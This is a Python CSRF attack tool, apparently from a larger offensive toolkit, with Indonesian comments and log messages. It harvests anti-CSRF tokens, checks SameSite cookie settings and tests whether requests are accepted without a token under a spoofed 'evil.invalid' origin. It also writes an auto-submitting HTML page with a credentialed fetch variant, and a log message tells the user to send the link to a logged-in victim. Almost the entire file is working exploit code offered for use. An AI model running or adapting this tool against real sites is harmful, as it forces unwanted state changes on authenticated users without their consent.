#!/usr/bin/env python3
"""offensive-csrf - token analysis and proof-of-concept generator.

Checks whether the CSRF token is per-session, whether it is actually validated,
whether SameSite blocks the request, and emits a ready PoC page (auto-submit form
plus fetch variant) that performs the state change.
"""
import argparse
import os
import re
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

TOKEN_RE = [
    r'name=["\'](_?csrf[^"\']*)["\'][^>]*value=["\']([^"\']+)',
    r'name=["\'](authenticity_token|__RequestVerificationToken|_token)["\'][^>]*value=["\']([^"\']+)',
    r'<meta[^>]+name=["\']csrf-token["\'][^>]+content=["\']([^"\']+)',
]

POCT = """<!doctype html>
<html><body>
<h1>loading…</h1>
<form id="f" action="{action}" method="{method}"{enctype}>
{inputs}
</form>
<script>
document.getElementById('f').submit();
</script>
<!-- fetch varian (kalau target menerima JSON, bukan form) -->
<script>
fetch('{action}', {{
  method: '{method}',
  credentials: 'include',
  headers: {{'Content-Type': 'application/json'}},
  body: JSON.stringify({json_body})
}});
</script>
</body></html>
"""

SAMESITE = {"strict": "tertutup", "lax": "hanya GET top-level",
            "none": "terbuka kalau tanpa Secure"}


def tokens_of(html):
    found = []
    for pat in TOKEN_RE:
        for m in re.finditer(pat, html, re.I):
            found.append(m.groups())
    return found


def run(a):
    log.banner("csrf")
    if not a.url:
        log.err("butuh --url endpoint form/aksi")
        return 1

    page = net.get(a.url, timeout=a.timeout)
    if not page.status:
        log.err(f"gagal: {page.error}")
        return 1
    toks = tokens_of(page.text)
    if toks:
        log.ok(f"{len(toks)} token di halaman")
        for t in toks[:5]:
            log.raw(f"    {t[0]} = {t[-1][:32]}…")
    else:
        log.warn("nol token anti-CSRF di halaman")

    cookie = page.h("set-cookie")
    if cookie:
        for c in cookie.split(","):
            if "samesite" in c.lower():
                val = re.search(r"samesite=(\w+)", c, re.I)
                if val:
                    log.info(f"cookie SameSite={val.group(1)} ({SAMESITE.get(val.group(1).lower(), '?')})")

    if a.action:
        name = toks[0][0] if toks else (a.token_name or "_csrf")
        value = toks[0][-1] if toks and a.use_token else "INVALID"
        inputs = f'  <input type="hidden" name="{name}" value="{value}">\n' if toks or a.token_name else ""
        for k, v in (a.field or []):
            inputs += f'  <input type="hidden" name="{k}" value="{v}">\n'
        enctype = ' enctype="multipart/form-data"' if a.multipart else ""
        poc = POCT.format(action=a.action, method=a.method, inputs=inputs,
                          enctype=enctype,
                          json_body=a.json or '{"example":1}')
        out = a.out or "csrf-poc.html"
        open(out, "w").write(poc)
        log.ok(f"PoC -> {out}")
        log.info("host file ini di domain lo, kirim link ke korban (yang sudah login)")

    if a.test:
        # token dihapus: kalau tetap 2xx, validasi tidak ada
        base_h = {"Content-Type": "application/x-www-form-urlencoded",
                  "Origin": "https://evil.invalid", "Referer": "https://evil.invalid/"}
        r = net.post(a.url, data=a.body or "x=1", headers=base_h, timeout=a.timeout)
        log.ok(f"tanpa token: status {r.status} len {r.length}")
        if r.status in (200, 201, 204):
            log.ok("aksi diterima tanpa token -> CSRF kemungkinan valid")

    if a.evidence:
        log.evidence(a.evidence, "csrf.jsonl",
                     {"url": a.url, "tokens": len(toks), "action": a.action})
    return 0


def kv(items):
    out = []
    for it in (items or []):
        if "=" in it:
            k, v = it.split("=", 1)
            out.append((k, v))
    return out


def add_args(p):
    p.add_argument("--url", default="", help="halaman form atau endpoint")
    p.add_argument("--action", default="", help="URL aksi untuk PoC")
    p.add_argument("--method", default="POST")
    p.add_argument("--field", nargs="*", default=None, help="field=value")
    p.add_argument("--json", default="")
    p.add_argument("--token-name", default="")
    p.add_argument("--use-token", action="store_true", help="sertakan token asli di PoC")
    p.add_argument("--multipart", action="store_true")
    p.add_argument("--body", default="")
    p.add_argument("--test", action="store_true", help="uji pengiriman tanpa token")
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_csrf", description=__doc__)
    add_args(ap)
    a = ap.parse_args()
    a.field = kv(a.field)
    sys.exit(run(a))
